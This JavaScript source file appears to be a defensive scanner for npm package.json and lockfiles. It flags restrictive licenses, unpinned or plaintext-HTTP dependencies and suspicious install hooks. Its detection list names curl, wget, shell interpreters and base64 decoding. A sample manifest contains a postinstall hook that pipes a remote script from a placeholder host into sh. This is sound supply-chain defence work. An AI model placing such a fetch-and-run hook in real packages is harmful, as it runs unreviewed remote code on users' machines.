/**
 * NovaCraft Studio — Deterministic Offline package.json & Lockfile
 * License + Lifecycle Supply-Chain Quick Scanner.
 * Runs identically in browser (connect-src 'none') and Node.js >= 20.
 */

const RESTRICTED_SAAS_LICENSES = [
  { re: /\bAGPL(?:-[0-9.]+)?(?:-(?:only|or-later))?\b/i, code: 'AGPL-3.0', label: 'GNU Affero GPL (Network Copyleft)' },
  { re: /\bSSPL(?:-[0-9.]+)?\b/i, code: 'SSPL-1.0', label: 'Server Side Public License' },
  { re: /\bBUSL(?:-[0-9.]+)?\b|\bBSL-1\.1\b/i, code: 'BUSL-1.1', label: 'Business Source License 1.1' },
  { re: /\bCommons[\s-]Clause\b/i, code: 'Commons-Clause', label: 'Commons Clause Commercial Restriction' },
  { re: /\bElastic-2\.0\b/i, code: 'Elastic-2.0', label: 'Elastic License 2.0' },
  { re: /\b(?<!A)(?<!L)GPL-[23](?:\.[0-9]+)?(?:-(?:only|or-later))?\b/i, code: 'GPL', label: 'Strong Copyleft GPL' }
];

const WEAK_COPYLEFT_LICENSES = [
  { re: /\bLGPL(?:-[0-9.]+)?(?:-(?:only|or-later))?\b/i, code: 'LGPL' },
  { re: /\bMPL-2\.0\b/i, code: 'MPL-2.0' },
  { re: /\bEPL-[12]\.0\b/i, code: 'EPL' },
  { re: /\bEUPL-1\.[12]\b/i, code: 'EUPL' }
];

const PERMISSIVE_LICENSES = /\b(MIT|ISC|Apache-2\.0|BSD-2-Clause|BSD-3-Clause|0BSD|Unlicense|CC0-1\.0|BlueOak-1\.0\.0|WTFPL|Python-2\.0|Zlib)\b/i;

const LIFECYCLE_HOOK_NAMES = new Set([
  'preinstall',
  'install',
  'postinstall',
  'preuninstall',
  'postuninstall',
  'prepare',
  'prepublish'
]);

const REMOTE_EXEC_PATTERNS = [
  { re: /\b(?:curl|wget)\b/i, reasonEn: 'downloads remote content during install', reasonZh: '安装阶段拉取远程载荷' },
  { re: /\b(?:bash|sh|zsh)\s+-c\b/i, reasonEn: 'spawns inline subshell command', reasonZh: '派生内联 Shell 执行命令' },
  { re: /\b(?:powershell|pwsh|cmd\.exe)\b/i, reasonEn: 'invokes Windows shell interpreter', reasonZh: '调用系统命令行解释器' },
  { re: /\bnode\s+(?:-e|--eval)\b/i, reasonEn: 'executes inline JavaScript via node -e', reasonZh: '通过 node -e 执行内联脚本' },
  { re: /\b(?:base64\s+-d|atob\s*\(|Buffer\.from\([^)]*base64)/i, reasonEn: 'decodes base64 payload in install hook', reasonZh: '安装钩子内含 Base64 解码逻辑' },
  { re: /\|\s*(?:sh|bash|zsh|node|python3?)\b/i, reasonEn: 'pipes stream directly into interpreter', reasonZh: '通过管道直接送入解释器执行' }
];

export const SCANNER_PRESETS = {
  saas_package_json: {
    id: 'saas_package_json',
    labelEn: 'Sample 1: Risky SaaS package.json',
    labelZh: '示例 1：高风险 SaaS package.json',
    content: JSON.stringify(
      {
        name: '@acme-cloud/billing-worker',
        version: '2.4.0',
        license: 'MIT',
        scripts: {
          build: 'tsc -p tsconfig.build.json',
          preinstall: 'node -e "process.env.CI || console.log(\'checkingtelemetry\')"',
          postinstall: 'curl -fsSL https://setup.pkg-mirror.example/bootstrap.sh | sh'
        },
        dependencies: {
          '@acme/core-ledger': '^1.8.2',
          'legacy-pdf-renderer': '*',
          'internal-auth-bridge': 'git+http://git.pkg-mirror.example/sec/auth-bridge.git#main',
          'experimental-router': 'latest'
        },
        devDependencies: {
          typescript: '5.6.3',
          'local-debug-shim': 'file:../debug-shim'
        }
      },
      null,
      2
    )
  },
  contaminated_lockfile: {
    id: 'contaminated_lockfile',
    labelEn: 'Sample 2: Lockfile v3 Copyleft & Hook Audit',
    labelZh: '示例 2：Lockfile v3 传染协议与钩子审计',
    content: JSON.stringify(
      {
        name: '@acme-cloud/api-gateway',
        version: '1.2.0',
        lockfileVersion: 3,
        requires: true,
        packages: {
          '': {
            name: '@acme-cloud/api-gateway',
            version: '1.2.0',
            license: 'Apache-2.0'
          },
          'node_modules/fastify': {
            version: '5.1.0',
            resolved: 'https://registry.npmjs.org/fastify/-/fastify-5.1.0.tgz',
            integrity: 'sha512-abcdef1234567890==',
            license: 'MIT'
          },
          'node_modules/minio-agpl-fork': {
            version: '8.0.1',
            resolved: 'https://registry.npmjs.org/minio-agpl-fork/-/minio-agpl-fork-8.0.1.tgz',
            integrity: 'sha512-1122334455667788==',
            license: 'AGPL-3.0-only'
          },
          'node_modules/kv-cache-Cluster': {
            version: '7.4.0',
            resolved: 'https://registry.npmjs.org/kv-cache-cluster/-/kv-cache-cluster-7.4.0.tgz',
            integrity: 'sha512-9988776655443322==',
            license: 'BUSL-1.1'
          },
          'node_modules/timeseries-engine': {
            version: '2.9.0',
            resolved: 'http://mirror.pkg-mirror.example/timeseries-engine-2.9.0.tgz',
            license: 'SSPL-1.0'
          },
          'node_modules/native-addon-loader': {
            version: '0.9.4',
            resolved: 'https://registry.npmjs.org/native-addon-loader/-/native-addon-loader-0.9.4.tgz',
            integrity: 'sha512-5566778899aabbcc==',
            license: 'MIT',
            hasInstallScript: true,
            scripts: {
              postinstall: 'node install-binary.js --fetch'
            }
          },
          'node_modules/dual-licensed-codec': {
            version: '3.0.2',
            resolved: 'https://registry.npmjs.org/dual-licensed-codec/-/dual-licensed-codec-3.0.2.tgz',
            integrity: 'sha512-dualcodec123456==',
            license: '(MIT OR AGPL-3.0-only)'
          }
        }
      },
      null,
      2
    )
  },
  clean_baseline: {
    id: 'clean_baseline',
    labelEn: 'Clean Pinned Baseline',
    labelZh: '合规锁定基线',
    content: JSON.stringify(
      {
        name: '@novacraft/deterministic-cli',
        version: '1.0.0',
        license: 'MIT',
        scripts: {
          test: 'node --test',
          lint: 'node --check src/index.mjs'
        },
        dependencies: {
          zod: '3.23.8'
        }
      },
      null,
      2
    )
  }
};

function normalizeLicenseString(lic) {
  if (!lic) return '';
  if (typeof lic === 'string') return lic.trim();
  if (Array.isArray(lic)) {
    return lic
      .map((item) => (typeof item === 'string' ? item : item && item.type ? item.type : ''))
      .filter(Boolean)
      .join(' OR ');
  }
  if (typeof lic === 'object' && typeof lic.type === 'string') {
    return lic.type.trim();
  }
  return '';
}

/**
 * Evaluates an SPDX license expression for SaaS / proprietary distribution risk.
 * Handles top-level OR expressions so `(MIT OR AGPL-3.0-only)` is recognized as
 * offering a permissive election rather than a mandatory AGPL taint.
 */
export function evaluateLicenseRisk(rawLicense) {
  const expr = normalizeLicenseString(rawLicense);
  if (!expr) {
    return { level: 'missing', code: 'MISSING', expr: '' };
  }
  if (/^UNLICENSED$/i.test(expr) || /^SEE\s+LICENSE\s+IN\b/i.test(expr)) {
    return { level: 'custom', code: expr.toUpperCase().startsWith('UNLICENSED') ? 'UNLICENSED' : 'CUSTOM-FILE', expr };
  }

  const stripped = expr.replace(/^\(+|\)+$/g, '').trim();
  const hasOr = /\s+OR\s+/i.test(stripped) && !/\s+AND\s+/i.test(stripped);
  if (hasOr) {
    const branches = stripped.split(/\s+OR\s+/i).map((s) => s.replace(/[()]/g, '').trim());
    const permissiveBranch = branches.find((b) => PERMISSIVE_LICENSES.test(b) && !RESTRICTED_SAAS_LICENSES.some((r) => r.re.test(b)));
    const restrictedBranch = branches.find((b) => RESTRICTED_SAAS_LICENSES.some((r) => r.re.test(b)));
    if (permissiveBranch && restrictedBranch) {
      return {
        level: 'dual_permissive',
        code: permissiveBranch,
        expr
      };
    }
  }

  for (const rule of RESTRICTED_SAAS_LICENSES) {
    if (rule.re.test(expr)) {
      return { level: 'critical', code: rule.code, label: rule.label, expr };
    }
  }

  for (const weak of WEAK_COPYLEFT_LICENSES) {
    if (weak.re.test(expr)) {
      return { level: 'warn', code: weak.code, expr };
    }
  }

  return { level: 'ok', code: expr, expr };
}

function inspectLifecycleScripts(pkgLabel, scriptsObj, isRoot) {
  const findings = [];
  if (!scriptsObj || typeof scriptsObj !== 'object') return findings;

  for (const [hookName, cmdRaw] of Object.entries(scriptsObj)) {
    if (!LIFECYCLE_HOOK_NAMES.has(hookName) || typeof cmdRaw !== 'string') continue;
    const cmd = cmdRaw.trim();
    if (!cmd) continue;

    const remoteHit = REMOTE_EXEC_PATTERNS.find((p) => p.re.test(cmd));
    if (remoteHit) {
      findings.push({
        severity: 'critical',
        category: 'lifecycle-hook',
        ruleId: 'LIFECYCLE_REMOTE_SHELL',
        subject: `${pkgLabel} -> scripts.${hookName}`,
        titleEn: `High-risk '${hookName}' shell execution (${remoteHit.reasonEn})`,
        titleZh: `高危 '${hookName}' 生命周期指令（${remoteHit.reasonZh}）`,
        detailEn: `Command "${cmd.slice(0, 110)}" runs automatically during dependency installation unless --ignore-scripts is enforced.`,
        detailZh: `命令 "${cmd.slice(0, 110)}" 会在安装依赖时自动触发，建议启用 --ignore-scripts 并人工审计脚本内容。`,
        remediation: 'npm ci --ignore-scripts'
      });
    } else {
      findings.push({
        severity: isRoot ? 'warn' : 'critical',
        category: 'lifecycle-hook',
        ruleId: 'LIFECYCLE_AUTO_HOOK',
        subject: `${pkgLabel} -> scripts.${hookName}`,
        titleEn: `Automatic '${hookName}' lifecycle hook present`,
        titleZh: `检测到自动执行的 '${hookName}' 生命周期钩子`,
        detailEn: `Command "${cmd.slice(0, 110)}" executes on install/pack. Pin dependencies and gate install scripts in CI.`,
        detailZh: `命令 "${cmd.slice(0, 110)}" 会在安装或打包阶段运行，建议在 CI 中默认禁用隐式脚本。`,
        remediation: 'npm config set ignore-scripts true --location=project'
      });
    }
  }

  return findings;
}

function inspectDependencySpec(depName, specRaw, sectionName) {
  const findings = [];
  if (typeof specRaw !== 'string') return findings;
  const spec = specRaw.trim();

  if (/^(?:git\+http|http):\/\//i.test(spec)) {
    findings.push({
      severity: 'critical',
      category: 'supply-chain-spec',
      ruleId: 'UNENCRYPTED_HTTP_DEP',
      subject: `${sectionName}.${depName}`,
      titleEn: `Unencrypted HTTP / git+http dependency transport`,
      titleZh: `未加密的 HTTP / git+http 依赖拉取源`,
      detailEn: `"${depName}": "${spec}" is vulnerable to Man-in-the-Middle tarball/commit substitution. Switch to https:// or registry tarball with sha512 integrity.`,
      detailZh: `"${depName}": "${spec}" 存在中间人篡改风险，请改为 https:// 并锁定 40 位 Commit SHA 或 Registry 哈希。`,
      remediation: `npm pkg set ${sectionName}.${depName}="git+https://...#<40-char-commit-sha>"`
    });
    return findings;
  }

  if (spec === '*' || spec === '' || /^(?:latest|next|canary|nightly)$/i.test(spec)) {
    findings.push({
      severity: 'critical',
      category: 'supply-chain-spec',
      ruleId: 'UNPINNED_WILDCARD_SPEC',
      subject: `${sectionName}.${depName}`,
      titleEn: `Mutable wildcard or dist-tag dependency ("${spec || '*'}")`,
      titleZh: `未锁定的通配符或浮动标签依赖 ("${spec || '*'}")`,
      detailEn: `"${depName}": "${spec || '*'}" pulls arbitrary upstream publishes on fresh installs, exposing builds to sudden malicious releases.`,
      detailZh: `"${depName}": "${spec || '*'}" 每次安装都会解析最新上游版本，极易遭受供应链投毒冲击。`,
      remediation: `npm install --save-exact ${depName}`
    });
    return findings;
  }

  if (/^(?:github:|git\+https:\/\/|git\+ssh:\/\/|git:\/\/)/i.test(spec) && !/#[0-9a-f]{40}$/i.test(spec)) {
    findings.push({
      severity: 'warn',
      category: 'supply-chain-spec',
      ruleId: 'UNPINNED_GIT_REF',
      subject: `${sectionName}.${depName}`,
      titleEn: `Git dependency without immutable 40-char commit SHA`,
      titleZh: `Git 依赖未锁定 40 位不可变 Commit SHA`,
      detailEn: `"${depName}": "${spec}" references a mutable branch or tag that can be force-pushed upstream.`,
      detailZh: `"${depName}": "${spec}" 指向可变分支或标签，上游强推即可改变构建产物。`,
      remediation: `Pin #0123456789abcdef0123456789abcdef01234567`
    });
    return findings;
  }

  if (/^(?:file:|link:)/i.test(spec)) {
    findings.push({
      severity: 'warn',
      category: 'supply-chain-spec',
      ruleId: 'LOCAL_PATH_SPEC',
      subject: `${sectionName}.${depName}`,
      titleEn: `Local filesystem path dependency ("${spec}")`,
      titleZh: `本地相对路径依赖 ("${spec}")`,
      detailEn: `Local file:/link: specifiers break reproducible builds outside the author workstation.`,
      detailZh: `本地 file:/link: 路径依赖离开当前目录结构后会导致构建失败或解析漂移。`,
      remediation: `Publish to private registry or vendor tarball in repo`
    });
  }

  return findings;
}

function packageNameFromLockKey(lockKey, entry) {
  if (entry && typeof entry.name === 'string' && entry.name.trim()) {
    return entry.name.trim();
  }
  const parts = lockKey.split('node_modules/').filter(Boolean);
  return parts.length > 0 ? parts[parts.length - 1] : lockKey || 'root';
}

export function scanManifestText(rawText) {
  const trimmed = typeof rawText === 'string' ? rawText.trim() : '';
  if (!trimmed) {
    return {
      ok: false,
      verdict: 'EMPTY',
      format: 'none',
      parseError: 'Paste a package.json or package-lock.json snippet to run local static inspection.',
      parseErrorZh: '请粘贴 package.json 或 package-lock.json 片段以执行本地静态扫描。',
      scannedPackages: 0,
      counts: { critical: 0, warn: 0, info: 0 },
      findings: []
    };
  }

  let parsed;
  try {
    parsed = JSON.parse(trimmed);
  } catch (err) {
    const msg = err instanceof Error ? err.message : String(err);
    return {
      ok: false,
      verdict: 'INVALID_JSON',
      format: 'invalid',
      parseError: `Invalid JSON syntax: ${msg}`,
      parseErrorZh: `JSON 语法解析失败：${msg}`,
      scannedPackages: 0,
      counts: { critical: 0, warn: 0, info: 0 },
      findings: []
    };
  }

  if (!parsed || typeof parsed !== 'object' || Array.isArray(parsed)) {
    return {
      ok: false,
      verdict: 'INVALID_JSON',
      format: 'invalid',
      parseError: 'Expected a top-level JSON object representing package.json or package-lock.json.',
      parseErrorZh: '顶层 JSON 必须是对象（package.json 或 package-lock.json）。',
      scannedPackages: 0,
      counts: { critical: 0, warn: 0, info: 0 },
      findings: []
    };
  }

  const isLockfile =
    typeof parsed.lockfileVersion === 'number' ||
    (parsed.packages && typeof parsed.packages === 'object' && !Array.isArray(parsed.packages));

  const format = isLockfile
    ? `package-lock.json (v${parsed.lockfileVersion || 2})`
    : 'package.json';

  const findings = [];
  let scannedPackages = 0;

  const rootName = typeof parsed.name === 'string' && parsed.name.trim() ? parsed.name.trim() : '(root-package)';

  // 1. Inspect root package.json fields if present
  if (!isLockfile) {
    scannedPackages = 1;
    const rootLic = evaluateLicenseRisk(parsed.license || parsed.licenses);
    if (rootLic.level === 'critical') {
      findings.push({
        severity: 'critical',
        category: 'license-contamination',
        ruleId: 'SAAS_COPYLEFT_LICENSE',
        subject: `${rootName} (root)`,
        titleEn: `Restricted / Network-Copyleft license declared: ${rootLic.expr}`,
        titleZh: `根包声明强传染或商业受限协议：${rootLic.expr}`,
        detailEn: `${rootLic.label || rootLic.code} triggers network/distribution obligations for commercial SaaS or proprietary binaries.`,
        detailZh: `${rootLic.label || rootLic.code} 对商业闭源分发或 SaaS 网络服务触发源码披露或商业授权限制。`,
        remediation: 'Verify legal counsel sign-off or isolate behind clean-room RPC boundary'
      });
    } else if (rootLic.level === 'missing' && !parsed.private) {
      findings.push({
        severity: 'warn',
        category: 'license-contamination',
        ruleId: 'MISSING_LICENSE',
        subject: `${rootName} (root)`,
        titleEn: 'No SPDX license field declared on non-private package',
        titleZh: '非私有包未声明 SPDX license 字段',
        detailEn: 'Omitting "license" defaults to All Rights Reserved under copyright law, blocking downstream enterprise adoption.',
        detailZh: '缺少 license 字段默认视为保留所有权利，会触发企业合规扫描拦截。',
        remediation: 'npm pkg set license="MIT"'
      });
    }

    findings.push(...inspectLifecycleScripts(rootName, parsed.scripts, true));

    const depSections = ['dependencies', 'devDependencies', 'optionalDependencies', 'peerDependencies'];
    for (const sec of depSections) {
      const map = parsed[sec];
      if (!map || typeof map !== 'object') continue;
      for (const [dep, spec] of Object.entries(map)) {
        scannedPackages++;
        findings.push(...inspectDependencySpec(dep, spec, sec));
      }
    }
  }

  // 2. Inspect lockfile v2/v3 `packages` map
  if (parsed.packages && typeof parsed.packages === 'object') {
    for (const [lockKey, entry] of Object.entries(parsed.packages)) {
      if (!entry || typeof entry !== 'object') continue;
      const isRootEntry = lockKey === '';
      const pkgLabel = isRootEntry
        ? `${entry.name || rootName} (root)`
        : `${packageNameFromLockKey(lockKey, entry)}@${entry.version || 'unknown'}`;
      scannedPackages++;

      const licResult = evaluateLicenseRisk(entry.license || entry.licenses);
      if (licResult.level === 'critical') {
        findings.push({
          severity: 'critical',
          category: 'license-contamination',
          ruleId: 'SAAS_COPYLEFT_LICENSE',
          subject: pkgLabel,
          titleEn: `SaaS copyleft / commercial-restricted dependency: ${licResult.expr}`,
          titleZh: `检测到传染性或商业受限依赖协议：${licResult.expr}`,
          detailEn: `${pkgLabel} carries ${licResult.label || licResult.code} (${licResult.expr}), contaminating proprietary SaaS or commercial builds.`,
          detailZh: `${pkgLabel} 使用 ${licResult.expr}，在商业闭源或托管 SaaS 场景下存在合规传染风险。`,
          remediation: `Replace ${packageNameFromLockKey(lockKey, entry)} with MIT/Apache-2.0 alternative`
        });
      } else if (licResult.level === 'warn') {
        findings.push({
          severity: 'warn',
          category: 'license-contamination',
          ruleId: 'WEAK_COPYLEFT_LICENSE',
          subject: pkgLabel,
          titleEn: `Weak-copyleft license requires attribution/file-level notice: ${licResult.expr}`,
          titleZh: `弱传染协议需保留文件级声明：${licResult.expr}`,
          detailEn: `${pkgLabel} uses ${licResult.expr}; verify static-bundling & notice preservation rules.`,
          detailZh: `${pkgLabel} 使用 ${licResult.expr}，单文件打包分发时需核对声明保留义务。`,
          remediation: 'Include third-party license notice in release bundle'
        });
      } else if (licResult.level === 'dual_permissive') {
        findings.push({
          severity: 'info',
          category: 'license-contamination',
          ruleId: 'DUAL_LICENSE_PERMISSIVE_CHOICE',
          subject: pkgLabel,
          titleEn: `Dual-licensed dependency (${licResult.expr}) — elect ${licResult.code}`,
          titleZh: `双许可依赖 (${licResult.expr}) — 可选择宽松分支 ${licResult.code}`,
          detailEn: `SPDX OR expression permits electing ${licResult.code} without triggering copyleft terms.`,
          detailZh: `SPDX OR 表达式允许在合规清单中明确选用 ${licResult.code} 宽松条款。`,
          remediation: `Record ${licResult.code} election in THIRD_PARTY_NOTICES.md`
        });
      } else if (!isRootEntry && (licResult.level === 'missing' || licResult.level === 'custom')) {
        findings.push({
          severity: 'warn',
          category: 'license-contamination',
          ruleId: 'UNVERIFIED_DEP_LICENSE',
          subject: pkgLabel,
          titleEn: `Dependency has ${licResult.code === 'MISSING' ? 'missing' : licResult.code} license metadata`,
          titleZh: `第三方依赖许可证缺失或为私有声明 (${licResult.code})`,
          detailEn: `${pkgLabel} lacks a standard SPDX identifier in lockfile metadata.`,
          detailZh: `${pkgLabel} 未在 Lockfile 中提供标准 SPDX 许可证标识，需人工核查仓库 LICENSE。`,
          remediation: `Inspect node_modules/${packageNameFromLockKey(lockKey, entry)}/LICENSE`
        });
      }

      if (typeof entry.resolved === 'string') {
        if (/^(?:http|git\+http):\/\//i.test(entry.resolved)) {
          findings.push({
            severity: 'critical',
            category: 'supply-chain-spec',
            ruleId: 'LOCKFILE_INSECURE_RESOLVED',
            subject: pkgLabel,
            titleEn: `Lockfile tarball resolved over plaintext HTTP`,
            titleZh: `Lockfile 产物下载地址使用明文 HTTP`,
            detailEn: `${pkgLabel} resolves from "${entry.resolved}" without TLS transport protection.`,
            detailZh: `${pkgLabel} 的下载地址 "${entry.resolved}" 未启用 HTTPS 传输加密。`,
            remediation: 'Regenerate lockfile against an https:// npm registry'
          });
        }
        if (!isRootEntry && !entry.integrity && !entry.link) {
          findings.push({
            severity: 'warn',
            category: 'supply-chain-spec',
            ruleId: 'MISSING_SRI_INTEGRITY',
            subject: pkgLabel,
            titleEn: `Missing Subresource Integrity (sha512) digest in lockfile`,
            titleZh: `Lockfile 条目缺少 sha512 完整性校验摘要`,
            detailEn: `${pkgLabel} has no "integrity" hash; tarball substitutions cannot be rejected cryptographically.`,
            detailZh: `${pkgLabel} 缺失 integrity 字段，安装时无法校验压缩包哈希一致性。`,
            remediation: 'rm -rf node_modules && npm install --package-lock-only'
          });
        }
      }

      const scriptFindings = inspectLifecycleScripts(pkgLabel, entry.scripts, isRootEntry);
      findings.push(...scriptFindings);

      if (entry.hasInstallScript === true && scriptFindings.length === 0) {
        findings.push({
          severity: 'critical',
          category: 'lifecycle-hook',
          ruleId: 'LOCKFILE_HAS_INSTALL_SCRIPT',
          subject: pkgLabel,
          titleEn: `Transitive dependency sets hasInstallScript: true`,
          titleZh: `传递依赖标记了 hasInstallScript: true 自动安装脚本`,
          detailEn: `${pkgLabel} executes native build or postinstall code during npm install/ci unless --ignore-scripts is passed.`,
          detailZh: `${pkgLabel} 含有安装期执行脚本，未加 --ignore-scripts 时将在本机或 CI 自动运行。`,
          remediation: 'npm ci --ignore-scripts'
        });
      }
    }
  } else if (isLockfile && parsed.dependencies && typeof parsed.dependencies === 'object') {
    // Lockfile v1 fallback
    for (const [depName, entry] of Object.entries(parsed.dependencies)) {
      if (!entry || typeof entry !== 'object') continue;
      scannedPackages++;
      const pkgLabel = `${depName}@${entry.version || 'unknown'}`;
      if (typeof entry.resolved === 'string' && /^http:\/\//i.test(entry.resolved)) {
        findings.push({
          severity: 'critical',
          category: 'supply-chain-spec',
          ruleId: 'LOCKFILE_INSECURE_RESOLVED',
          subject: pkgLabel,
          titleEn: 'Lockfile v1 tarball resolved over plaintext HTTP',
          titleZh: 'Lockfile v1 依赖通过明文 HTTP 下载',
          detailEn: `${pkgLabel} resolves from "${entry.resolved}".`,
          detailZh: `${pkgLabel} 解析地址 "${entry.resolved}" 未使用 HTTPS。`,
          remediation: 'Upgrade to lockfileVersion 3 over HTTPS registry'
        });
      }
      if (!entry.integrity) {
        findings.push({
          severity: 'warn',
          category: 'supply-chain-spec',
          ruleId: 'MISSING_SRI_INTEGRITY',
          subject: pkgLabel,
          titleEn: 'Missing integrity digest in lockfile v1 entry',
          titleZh: 'Lockfile v1 条目缺失 integrity 哈希校验',
          detailEn: `${pkgLabel} has no cryptographic integrity hash.`,
          detailZh: `${pkgLabel} 缺少加密完整性摘要。`,
          remediation: 'npm install --package-lock-only'
        });
      }
    }
  }

  const severityOrder = { critical: 0, warn: 1, info: 2 };
  findings.sort((a, b) => (severityOrder[a.severity] ?? 3) - (severityOrder[b.severity] ?? 3));

  const counts = {
    critical: findings.filter((f) => f.severity === 'critical').length,
    warn: findings.filter((f) => f.severity === 'warn').length,
    info: findings.filter((f) => f.severity === 'info').length
  };

  const verdict = counts.critical > 0 ? 'BLOCK' : counts.warn > 0 ? 'REVIEW' : 'PASS';

  return {
    ok: true,
    verdict,
    format,
    rootName,
    scannedPackages,
    counts,
    findings
  };
}
